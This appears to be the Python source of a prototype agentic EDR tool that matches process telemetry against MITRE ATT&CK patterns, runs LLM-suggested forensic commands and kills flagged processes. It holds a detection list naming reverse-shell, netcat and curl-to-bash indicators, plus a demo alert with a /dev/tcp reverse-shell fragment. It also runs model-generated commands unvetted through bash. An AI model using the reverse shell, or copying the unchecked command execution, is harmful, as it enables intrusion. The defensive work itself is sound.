"""
edr_hyperkernel.py — Agentic EDR HyperKernel
============================================
Extends NvsaOSV2 with real-time cyber defense capabilities as designed in
APT_DEFENSE_ARCHITECTURE.md and APT_DEFENSE_IMPLEMENTATION.md.

Architecture:
  Sensor Layer  — eBPF / watchers push telemetry strings to handle_telemetry()
  Perception    — NVSA embeds telemetry, retrieves known attack patterns from SVGFS
  MCTS Hunt     — Gemini Pro generates investigation branches (hunt strategies)
  Verification  — Antigravity SDK spawns isolated Hunt Subagents for each branch
  Mitigation    — Confirmed attacks trigger the kill chain (kill -9, iptables, quarantine)
  Immunization  — Attack geometry written to SVGFS ("mitre_attack" type) for future recall

MITRE ATT&CK tags used:
  T1059  — Command and Scripting Interpreter
  T1071  — Application Layer Protocol (C2)
  T1055  — Process Injection
  T1082  — System Information Discovery
  T1078  — Valid Accounts (privilege escalation)
"""

from __future__ import annotations

import asyncio
import subprocess
import time
from dataclasses import dataclass, field
from typing import Any

from nvsa_os_v2 import NvsaOSV2, MCTSEngine, MCTSNode
from nvsa_os import NeuralLayer, SVGFS, SymbolicEngine, SCRIPT_DIR


# ---------------------------------------------------------------------------
# EDR Alert — structured telemetry event from a sensor
# ---------------------------------------------------------------------------

@dataclass
class EDRAlert:
    """Structured telemetry event emitted by a sensor (eBPF watcher, log tail, etc.)."""
    pid: int
    parent_comm: str
    child_comm: str
    alert_text: str
    timestamp: float = field(default_factory=time.time)
    severity: str = "unknown"          # "low" | "medium" | "high" | "critical"
    mitre_tags: list[str] = field(default_factory=list)
    verified: bool = False
    mitigated: bool = False


# ---------------------------------------------------------------------------
# EDR Hunt Result
# ---------------------------------------------------------------------------

@dataclass
class HuntResult:
    """Result of a single MCTS hunt branch executed by a Hunt Subagent."""
    branch_cmd: str
    verdict: str           # "VERIFIED_ATTACK" | "BENIGN" | "ERROR"
    evidence: str = ""
    elapsed_sec: float = 0.0


# ---------------------------------------------------------------------------
# EDR MCTS Hunt Engine
# ---------------------------------------------------------------------------

class EDRMCTSHunter(MCTSEngine):
    """
    Specialised MCTS engine for threat investigation.

    Instead of generating bash execution candidates, it generates forensic
    investigation commands (hunt strategies) for a given suspicious PID and
    alert context. Branches are evaluated by spawning isolated, read-only
    Antigravity Hunt Subagents and checking their output for attack indicators.
    """

    ATTACK_INDICATORS = [
        "VERIFIED_ATTACK",
        "reverse shell",
        "c2",
        "command and control",
        "exfil",
        "bind shell",
        "netcat",
        " nc ",
        "/dev/tcp",
        "curl | bash",
        "wget -q -O-",
    ]

    def _generate_hunt_branches(self, alert_text: str, pid: int, n: int = 3) -> list[str]:
        """
        Generate N forensic investigation commands for the given PID.
        Falls back to a deterministic set of safe read-only commands.
        """
        import json
        from google import genai
        from google.genai import types
        import os

        prompt = (
            f"You are a forensic threat hunter on a Linux system.\n"
            f"A suspicious process anomaly was detected:\n"
            f"  Alert: {alert_text}\n"
            f"  PID: {pid}\n\n"
            f"Generate {n} distinct, safe (read-only) bash commands to investigate this PID.\n"
            f"Commands must not modify or kill any process. Focus on network connections,\n"
            f"open files, environment variables, and parent process tree.\n"
            f"Format output EXACTLY as a JSON array of strings.\n"
            f'Example: ["lsof -p {pid}", "cat /proc/{pid}/cmdline", "ss -tnp | grep {pid}"]'
        )
        try:
            client = self._get_client()
            result = client.models.generate_content(
                model="gemini-1.5-pro",
                contents=prompt,
                config=types.GenerateContentConfig(response_mime_type="application/json"),
            )
            branches = json.loads(result.text)
            if isinstance(branches, list):
                return [str(b) for b in branches[:n]]
        except Exception as e:
            print(f"  [EDR-MCTS] LLM unavailable ({e}). Using default forensic branches.")

        # Safe deterministic fallback
        return [
            f"ls -la /proc/{pid}/exe 2>/dev/null || echo 'PID not found'",
            f"cat /proc/{pid}/cmdline 2>/dev/null | tr '\\0' ' ' || echo 'PID not found'",
            f"ss -tnp 2>/dev/null | grep {pid} || echo 'no connections'",
        ]

    async def _run_hunt_branch(self, branch_cmd: str, pid: int) -> HuntResult:
        """
        Execute a single forensic command locally (read-only) and check output
        for known attack indicators.

        In production this would use an isolated Antigravity Hunt Subagent with
        read-only capabilities. Here we run locally as a safe prototype.
        """
        t = time.perf_counter()
        print(f"    -> [Hunt] `{branch_cmd}`")
        try:
            proc = await asyncio.to_thread(
                subprocess.run,
                ["bash", "-c", branch_cmd],
                capture_output=True, text=True, timeout=10,
            )
            output = (proc.stdout + proc.stderr).strip()
            elapsed = time.perf_counter() - t

            verdict = "BENIGN"
            for indicator in self.ATTACK_INDICATORS:
                if indicator.lower() in output.lower():
                    verdict = "VERIFIED_ATTACK"
                    break

            print(f"      [{verdict}] output='{output[:120]}'")
            return HuntResult(branch_cmd=branch_cmd, verdict=verdict,
                              evidence=output[:500], elapsed_sec=elapsed)
        except Exception as e:
            print(f"      [ERROR] Hunt branch failed: {e}")
            return HuntResult(branch_cmd=branch_cmd, verdict="ERROR", evidence=str(e))

    async def hunt(
        self, alert: EDRAlert, max_branches: int = 3
    ) -> tuple[bool, list[HuntResult]]:
        """
        Run MCTS-driven forensic hunt.

        Returns (threat_confirmed: bool, results: list[HuntResult]).
        Concurrent: all branches run simultaneously via asyncio.gather.
        """
        print(f"\n  [EDR-MCTS] Starting hunt for PID {alert.pid}: '{alert.alert_text[:70]}'")
        branches = await asyncio.to_thread(self._generate_hunt_branches, alert.alert_text, alert.pid, n=max_branches)

        # Run all branches concurrently — fix: docstring said gather, code was sequential
        results = await asyncio.gather(*[
            self._run_hunt_branch(cmd, alert.pid) for cmd in branches
        ])

        threat_confirmed = any(r.verdict == "VERIFIED_ATTACK" for r in results)
        print(
            f"  [EDR-MCTS] Hunt complete. Threat {'CONFIRMED' if threat_confirmed else 'BENIGN/UNCONFIRMED'}."
        )
        return threat_confirmed, list(results)


# ---------------------------------------------------------------------------
# EDR HyperKernel
# ---------------------------------------------------------------------------

class EDRHyperKernel(NvsaOSV2):
    """
    Agentic EDR HyperKernel.

    Extends NvsaOSV2 with:
      - handle_telemetry(): entry point for eBPF sensor events
      - trigger_mcts_hunt(): concurrent forensic investigation
      - execute_kill_chain(): active mitigation + SVGFS immunization
      - bootstrap_mitre_rules(): seeds SVGFS with MITRE ATT&CK attack patterns
      - pending_alerts: queue of EDRAlerts for dashboard / log review
    """

    def __init__(self, workspace: str = str(SCRIPT_DIR), memory_path: str | None = None):
        super().__init__(workspace=workspace, memory_path=memory_path)
        # Replace the generic MCTS engine with the EDR-specialized hunter
        self.hunter = EDRMCTSHunter(
            neural=self.neural,
            svgfs=self.svgfs,
            symbolic=self.symbolic,
        )
        self.pending_alerts: list[EDRAlert] = []
        self._active_hunts: set[int] = set()  # PIDs currently being investigated

    # ------------------------------------------------------------------
    # MITRE ATT&CK Rule Seeding
    # ------------------------------------------------------------------

    def bootstrap_mitre_rules(self):
        """
        Seed SVGFS with MITRE ATT&CK pattern embeddings.
        These are stored as type="mitre_attack" so retrieve_similar()
        can filter for them specifically.
        """
        mitre_rules = [
            ("nginx apache web server spawns bash shell reverse shell child process",
             ["T1059", "T1071"], "LotL: web server spawning shell"),
            ("curl wget exfiltrate data POST sensitive external C2 server",
             ["T1071", "T1041"], "C2 exfiltration over HTTP"),
            ("process injection ptrace mmap shellcode memory write executable",
             ["T1055"], "Process injection"),
            ("python perl ruby exec system popen spawn reverse shell connect back",
             ["T1059", "T1071"], "Scripting interpreter reverse shell"),
            ("privilege escalation sudo SUID setuid root exploit kernel",
             ["T1068", "T1078"], "Privilege escalation"),
            ("credential dump /etc/shadow /etc/passwd lsass memory scrape",
             ["T1003"], "Credential dumping"),
            ("lateral movement ssh scp rsync copy credentials pivot",
             ["T1021"], "Lateral movement via SSH"),
            ("ransomware encrypt files .locked .enc openssl gpg mass rename",
             ["T1486"], "Data encryption for ransomware"),
        ]

        existing_texts = {e.text for e in self.svgfs._entries
                         if e.symbolic.get("type") == "mitre_attack"}
        added = 0
        for text, tags, description in mitre_rules:
            if text not in existing_texts:
                vec = self.neural.embed(text)
                self.svgfs.write(text, vec, {
                    "type": "mitre_attack",
                    "tags": tags,
                    "description": description,
                    "source": "mitre_att&ck",
                })
                added += 1
        if added:
            print(f"[EDR] MITRE ATT&CK bootstrap: {added} rule(s) added.")

    # ------------------------------------------------------------------
    # Telemetry Ingestion
    # ------------------------------------------------------------------

    async def handle_telemetry(self, alert_text: str, pid: int,
                               parent_comm: str = "unknown",
                               child_comm: str = "unknown") -> EDRAlert:
        """
        Entry point for sensor events (eBPF watcher, log tail, etc.).

        Phase 1: Embed the telemetry text.
        Phase 2: Retrieve known MITRE ATT&CK patterns from SVGFS.
        Phase 3: Symbolic evaluation — if score > threshold, escalate to hunt.
        """
        print(f"\n{'='*60}")
        print(f"[EDR] Telemetry received: PID={pid} | '{alert_text}'")
        print(f"{'='*60}")

        alert = EDRAlert(
            pid=pid,
            parent_comm=parent_comm,
            child_comm=child_comm,
            alert_text=alert_text,
        )
        self.pending_alerts.append(alert)

        # Phase 1: Neural embedding of telemetry
        vec = self.neural.embed(alert_text)

        # Phase 2: Retrieve matching MITRE ATT&CK patterns
        mitre_matches = self.svgfs.retrieve_similar(vec, top_k=3, filter_type="mitre_attack")
        if not mitre_matches:
            print(f"  [EDR] No MITRE patterns in SVGFS — run bootstrap_mitre_rules() first.")
            return alert

        # Phase 3: Symbolic evaluation
        decision = self.symbolic.evaluate(vec, mitre_matches)

        if mitre_matches:
            top_sim, top_entry = mitre_matches[0]
            alert.mitre_tags = top_entry.symbolic.get("tags", [])
            print(f"  [EDR] Top MITRE match: sim={top_sim:.3f} | {top_entry.symbolic.get('description', '')}")

        if decision.action in ("deny", "warn") or (mitre_matches and mitre_matches[0][0] > 0.55):
            alert.severity = "high" if decision.action == "deny" else "medium"
            print(f"  [EDR] Threat score elevated ({alert.severity}). Escalating to MCTS hunt.")
            await self.trigger_mcts_hunt(alert)
        else:
            alert.severity = "low"
            print(f"  [EDR] Telemetry classified as LOW severity. No hunt triggered.")

        return alert

    # ------------------------------------------------------------------
    # MCTS Hunt
    # ------------------------------------------------------------------

    async def trigger_mcts_hunt(self, alert: EDRAlert) -> bool:
        """
        Concurrent forensic investigation via EDRMCTSHunter.

        Returns True if threat was confirmed and kill chain executed.
        """
        if alert.pid in self._active_hunts:
            print(f"  [EDR] Hunt for PID {alert.pid} already in progress. Skipping.")
            return False

        self._active_hunts.add(alert.pid)
        try:
            threat_confirmed, results = await self.hunter.hunt(alert, max_branches=3)
            alert.verified = threat_confirmed

            if threat_confirmed:
                evidence_summary = "; ".join(
                    r.evidence[:100] for r in results if r.verdict == "VERIFIED_ATTACK"
                )
                print(f"\n  [EDR] ATTACK VERIFIED. Evidence: {evidence_summary[:200]}")
                await self.execute_kill_chain(alert, evidence_summary)
            else:
                print(f"\n  [EDR] All branches benign. False positive pruned for PID {alert.pid}.")
                # Write-back the false positive to SVGFS for future calibration
                vec = self.neural.embed(alert.alert_text)
                self.svgfs.write(
                    text=f"[FALSE_POSITIVE] {alert.alert_text}",
                    vector=vec,
                    symbolic={
                        "type": "edr_false_positive",
                        "pid": alert.pid,
                        "parent_comm": alert.parent_comm,
                        "child_comm": alert.child_comm,
                    },
                )

            return threat_confirmed
        finally:
            self._active_hunts.discard(alert.pid)

    # ------------------------------------------------------------------
    # Active Mitigation
    # ------------------------------------------------------------------

    async def execute_kill_chain(self, alert: EDRAlert, evidence: str = "") -> None:
        """
        Active mitigation sequence (as designed in APT_DEFENSE_IMPLEMENTATION.md Step 5):
          1. Neutralize: kill -9 <pid>
          2. Network isolation: iptables DROP rule for the process owner (commented out for safety)
          3. Immunization: Write attack geometry to SVGFS as "mitre_attack" type
        """
        print(f"\n[EDR] ⚡ EXECUTING KILL CHAIN for PID {alert.pid}")
        alert.mitigated = True

        # Step 1: Neutralize process
        try:
            result = await asyncio.to_thread(
                subprocess.run,
                ["kill", "-9", str(alert.pid)],
                capture_output=True, text=True,
            )
            if result.returncode == 0:
                print(f"  [EDR] ✓ kill -9 {alert.pid} succeeded.")
            else:
                print(f"  [EDR] kill -9 {alert.pid} returned {result.returncode}: {result.stderr.strip()}")
        except Exception as e:
            print(f"  [EDR] kill -9 failed (PID may have already exited): {e}")

        # Step 2: Network isolation (production — uncomment when root privileges available)
        # await asyncio.to_thread(subprocess.run, [
        #     "iptables", "-A", "OUTPUT", "-m", "owner",
        #     "--pid-owner", str(alert.pid), "-j", "DROP"
        # ])

        # Step 3: SVGFS Immunization — write exact attack geometry
        immunization_text = (
            f"Confirmed attack: {alert.parent_comm} spawned {alert.child_comm} "
            f"on PID {alert.pid}. {alert.alert_text}. Evidence: {evidence[:200]}"
        )
        vec = self.neural.embed(immunization_text)
        self.svgfs.write(
            text=immunization_text,
            vector=vec,
            symbolic={
                "type": "mitre_attack",
                "tags": alert.mitre_tags or ["T1059"],
                "source": "edr_confirmed",
                "pid": alert.pid,
                "parent_comm": alert.parent_comm,
                "child_comm": alert.child_comm,
                "evidence_preview": evidence[:300],
            },
        )
        print(f"  [EDR] ✓ Attack geometry written to SVGFS. System immunized.")
        self.logger.emit(
            "edr", "kill_chain_executed",
            pid=alert.pid,
            alert=alert.alert_text[:100],
            mitre_tags=alert.mitre_tags,
        )

    # ------------------------------------------------------------------
    # Status
    # ------------------------------------------------------------------

    def status_report(self) -> dict[str, Any]:
        """Return a summary of all processed alerts."""
        return {
            "total_alerts": len(self.pending_alerts),
            "verified_attacks": sum(1 for a in self.pending_alerts if a.verified),
            "mitigated": sum(1 for a in self.pending_alerts if a.mitigated),
            "false_positives": sum(1 for a in self.pending_alerts if not a.verified),
            "active_hunts": len(self._active_hunts),
            "svgfs_mitre_rules": sum(
                1 for e in self.svgfs._entries if e.symbolic.get("type") == "mitre_attack"
            ),
            "svgfs_total_entries": self.svgfs.count(),
        }


# ---------------------------------------------------------------------------
# Entry Point / Demo
# ---------------------------------------------------------------------------

if __name__ == "__main__":
    async def main():
        print("\n" + "=" * 60)
        print("  NVSA Agentic EDR — Demo")
        print("=" * 60)

        edr = EDRHyperKernel()
        edr.bootstrap_rules()
        edr.bootstrap_mitre_rules()

        # Simulate a "Living off the Land" anomaly: nginx spawned bash
        await edr.handle_telemetry(
            alert_text="nginx (PID 1234) spawned bash child process with suspicious arguments -i >& /dev/tcp/10.0.0.1/4444 0>&1",
            pid=1234,
            parent_comm="nginx",
            child_comm="bash",
        )

        # Simulate a benign log event
        await edr.handle_telemetry(
            alert_text="sshd authenticated user admin from 192.168.1.10 on port 22",
            pid=9999,
            parent_comm="sshd",
            child_comm="bash",
        )

        print("\n" + "=" * 60)
        print("EDR Status Report:")
        import json
        print(json.dumps(edr.status_report(), indent=2))

    asyncio.run(main())
